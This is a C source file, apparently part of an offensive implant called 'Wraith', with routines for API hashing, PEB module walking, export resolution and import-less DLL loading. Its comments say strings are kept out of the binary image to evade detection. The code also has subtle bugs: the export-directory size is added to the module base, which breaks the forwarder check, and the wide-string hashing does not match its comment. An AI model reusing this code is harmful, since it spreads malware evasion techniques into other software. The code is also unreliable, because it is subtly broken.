#include <Wraith.h>

/*!
 *  extended string hasher. works on both ascii and wide buffers.
 *  for wide buffers the length is the size in bytes. the null bytes of
 *  every wide char get skipped but still count into the hash
 */
ULONG HashEx(
    IN PVOID String,
    IN ULONG Length,
    IN BOOL  Upper
) {
    ULONG  Hash = HASH_KEY;
    PUCHAR Ptr  = String;

    if ( ! String ) {
        return 0;
    }

    do {
        UCHAR Character = *Ptr;

        if ( ! Length ) {
            if ( ! *Ptr ) {
                break;
            }
        } else {
            if ( ( ULONG ) ( C_PTR( Ptr ) - String ) >= Length ) {
                break;
            }

            if ( ! *Ptr ) {
                ++Ptr;
            }
        }

        if ( Upper && Character >= 'a' ) {
            Character -= 0x20;
        }

        Hash = ( ( Hash << 5 ) + Hash ) + Character;

        ++Ptr;
    } while ( TRUE );

    return Hash;
}

/*!
 *  load a module from the PEB InLoadOrderModuleList by hash
 */
PVOID LdrModulePeb(
    IN DWORD Hash
) {
    PLDR_DATA_TABLE_ENTRY Ldr = NULL;
    PLIST_ENTRY           Hdr = NULL;
    PLIST_ENTRY           Ent = NULL;
    PPEB                  Peb = NULL;

    /* does not touch the instance. this gets called from the dll entry
     * before the instance is up */
    Peb = NtCurrentTeb()->ProcessEnvironmentBlock;
    Hdr = & Peb->Ldr->InLoadOrderModuleList;
    Ent = Hdr->Flink;

    for ( ; Hdr != Ent ; Ent = Ent->Flink ) {
        Ldr = C_PTR( Ent );

        if ( HashEx( Ldr->BaseDllName.Buffer, Ldr->BaseDllName.Length, TRUE ) == Hash ) {
            return Ldr->DllBase;
        }
    }

    return NULL;
}

/*!
 *  walk the export table of a module and resolve a function by hash.
 *  instance free on purpose. this gets called before the instance is
 *  up and from the dll entry
 */
PVOID LdrFunctionAddr(
    IN PVOID Module,
    IN DWORD Hash
) {
    PIMAGE_NT_HEADERS       NtHeader         = { 0 };
    PIMAGE_EXPORT_DIRECTORY ExpDirectory     = { 0 };
    SIZE_T                  ExpDirectorySize = { 0 };
    PDWORD                  AddrOfFunctions  = { 0 };
    PDWORD                  AddrOfNames      = { 0 };
    PWORD                   AddrOfOrdinals   = { 0 };
    PVOID                   FunctionAddr     = { 0 };
    PCHAR                   FunctionName     = { 0 };
    ANSI_STRING             AnsiString       = { 0 };

    if ( ! Module || ! Hash )
        return NULL;

    NtHeader         = C_PTR( B_PTR( Module ) + ( ( PIMAGE_DOS_HEADER ) Module )->e_lfanew );
    ExpDirectory     = C_PTR( B_PTR( Module ) + NtHeader->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress );
    ExpDirectorySize = U_PTR( B_PTR( Module ) + NtHeader->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].Size );

    AddrOfNames      = C_PTR( B_PTR( Module ) + ExpDirectory->AddressOfNames );
    AddrOfFunctions  = C_PTR( B_PTR( Module ) + ExpDirectory->AddressOfFunctions );
    AddrOfOrdinals   = C_PTR( B_PTR( Module ) + ExpDirectory->AddressOfNameOrdinals );

    for ( DWORD i = 0; i < ExpDirectory->NumberOfNames; i++ )
    {
        FunctionName = ( PCHAR ) B_PTR( Module ) + AddrOfNames[ i ];
        if ( HashEx( FunctionName, 0, TRUE ) == Hash )
        {
            FunctionAddr = C_PTR( B_PTR( Module ) + AddrOfFunctions[ AddrOfOrdinals[ i ] ] );

            /* forwarders point back into the export directory. resolve them
             * through LdrGetProcedureAddress like the loader would. resolved
             * straight from ntdll since the instance might not exist yet */
            if ( ( ULONG_PTR ) FunctionAddr >= ( ULONG_PTR ) ExpDirectory &&
                 ( ULONG_PTR ) FunctionAddr <  ( ULONG_PTR ) ExpDirectory + ExpDirectorySize )
            {
                NTSTATUS ( NTAPI *LdrGetProcAddr ) ( PVOID, PANSI_STRING, ULONG, PVOID* ) = NULL;
                PVOID    Ntdll = LdrModulePeb( H_MODULE_NTDLL );

                if ( Ntdll ) {
                    LdrGetProcAddr = LdrFunctionAddr( Ntdll, H_FUNC_LDRGETPROCEDUREADDRESS );
                }

                AnsiString.Length        = StringLengthA( FunctionName );
                AnsiString.MaximumLength = AnsiString.Length + sizeof( CHAR );
                AnsiString.Buffer        = FunctionName;

                if ( ! LdrGetProcAddr || ! NT_SUCCESS( LdrGetProcAddr( Module, &AnsiString, 0, &FunctionAddr ) ) ) {
                    return NULL;
                }
            }

            break;
        }
    }

    return FunctionAddr;
}

/*!
 *  load a module without touching the import table. the name is built
 *  on the stack so it never ends up as a static string in the image
 */
PVOID LdrModuleLoad(
    IN LPCSTR ModuleName
) {
    WCHAR          NameW[ MAX_PATH ] = { 0 };
    UNICODE_STRING UnicodeString     = { 0 };
    PVOID          Module            = NULL;
    NTSTATUS       NtStatus          = 0;
    SIZE_T         Index             = 0;

    if ( ! ModuleName ) {
        return NULL;
    }

    /* already loaded? */
    for ( SIZE_T i = 0; ModuleName[ i ]; i++ )
    {
        CHAR C = ModuleName[ i ];

        if ( C >= 'A' && C <= 'Z' ) {
            C += 0x20;
        }

        NameW[ i ]     = C;
        NameW[ i + 1 ] = L'.';
        NameW[ i + 2 ] = L'd';
        NameW[ i + 3 ] = L'l';
        NameW[ i + 4 ] = L'l';
        NameW[ i + 5 ] = L'\0';

        Index = i;
    }

    /* the hash compares against the upper cased PEB name */
    for ( SIZE_T i = 0; i < Index + 5; i++ )
    {
        if ( NameW[ i ] >= 'a' ) {
            NameW[ i ] -= 0x20;
        }
    }

    if ( ( Module = LdrModulePeb( HashEx( NameW, ( ULONG ) ( ( Index + 5 ) * sizeof( WCHAR ) ), TRUE ) ) ) ) {
        return Module;
    }

    /* not loaded yet. bring it in through LdrLoadDll */
    for ( SIZE_T i = 0; i < Index + 5; i++ )
    {
        if ( NameW[ i ] >= 'A' ) {
            NameW[ i ] += 0x20;
        }
    }

    UnicodeString.Buffer        = NameW;
    UnicodeString.Length        = ( USHORT ) ( ( Index + 5 ) * sizeof( WCHAR ) );
    UnicodeString.MaximumLength = UnicodeString.Length + sizeof( WCHAR );

    if ( ! NT_SUCCESS( NtStatus = Instance->Win32.LdrLoadDll( NULL, 0, &UnicodeString, &Module ) ) ) {
        PRINTF( "LdrLoadDll Failed: %lx\n", NtStatus )
        NtSetLastError( NtStatus );
    }

    MemZero( NameW, sizeof( NameW ) );
    MemZero( &UnicodeString, sizeof( UnicodeString ) );

    return Module;
}
